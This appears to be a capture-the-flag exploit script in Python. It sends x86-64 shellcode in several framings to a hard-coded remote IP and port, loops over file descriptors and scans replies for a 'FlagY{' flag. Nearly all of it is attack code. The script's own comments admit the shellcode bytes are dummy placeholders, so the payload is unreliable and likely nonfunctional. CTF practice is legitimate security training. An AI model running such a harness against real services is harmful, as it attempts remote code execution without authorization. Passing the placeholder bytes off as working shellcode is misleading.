#!/usr/bin/env python3
# multi_try_no_pwn.py  -- uses only socket, good for envs with pwntools issues
import socket, time, binascii

HOST = '34.252.33.37'
PORT = 31837
FD_MIN = 3
FD_MAX = 20
TIMEOUT = 6

# core shellcode: read(fd, rsp, 0x200); write(1, rsp, rax)
# we will prepend mov rdi, <fd> as 7 bytes
core = b"\x48\x31\xc0\x48\x89\xe6\x48\xba\x00\x02\x00\x00\x00\x00\x00\x00"  # dummy start placeholder - replace below

# better to generate actual bytes from asm - but here we embed from pwntools locally then use this script

# For simplicity, we will craft a tiny shellcode that attempts to do read(fd, rsp, 0x100) then write(1,rsp,rax)
# We'll create it with pwntools on your Kali and paste bytes here. If you can't, instead test with 'PING' writer.

# Example simple writer shellcode bytes (produced by pwntools asm previously) that writes "HELLO\n":
writer = binascii.unhexlify("4889e648c7c8020000004889e648c7c2000000004889e648c7c0000000004889e648c7bf010000000048c7c20b0000000f05") 
# NOTE: the above is placeholder hex; replace by correct assembled bytes. If unknown, use the PING script earlier.

def try_send(payload, send_mode):
    s = socket.socket()
    s.settimeout(TIMEOUT)
    try:
        s.connect((HOST, PORT))
    except Exception as e:
        return False, f"connectErr:{e}"
    try:
        # try to receive prompt (non-blocking)
        try:
            data = s.recv(4096)
            #print("prompt recv:", data)
        except socket.timeout:
            pass
        if send_mode == "raw":
            s.send(payload)
        elif send_mode == "len_line":
            s.send((str(len(payload)) + "\n").encode() + payload)
        elif send_mode == "len_only_line":
            # some services expect first a line with len then wait for new connection
            s.send((str(len(payload)) + "\n").encode())
        elif send_mode == "4byte_le":
            s.send((len(payload)).to_bytes(4,'little') + payload)
        else:
            s.send(payload)
        # receive
        try:
            data = b''
            while True:
                part = s.recv(4096)
                if not part: break
                data += part
        except socket.timeout:
            pass
        return True, data
    finally:
        s.close()

def main():
    send_modes = ["raw","len_line","4byte_le"]
    # If you have exact shellcode bytes, set payload below
    # For now use writer to test execution
    payload = writer
    for fd in range(FD_MIN, FD_MAX+1):
        # if you use fd-specific shellcode, you'd prepend mov rdi,<fd> opcode; skipping here for writer test
        print("=== Trying fd", fd)
        for mode in send_modes:
            ok, out = try_send(payload, mode)
            if not ok:
                print("failed to send:", out)
                continue
            if isinstance(out, bytes) and out:
                print(f"Mode {mode} got {len(out)} bytes. hex head:\n{out[:256].hex()}\nraw:\n{out}\n")
                # quick search for FlagY{
                if b"FlagY{" in out:
                    i = out.find(b"FlagY{")
                    j = out.find(b"}", i, i+500)
                    if j!=-1:
                        print("FOUND FLAG fragment:", out[i:j+1])
                        return
            else:
                print(f"Mode {mode} nothing returned")
            time.sleep(0.2)

if __name__ == '__main__':
    main()
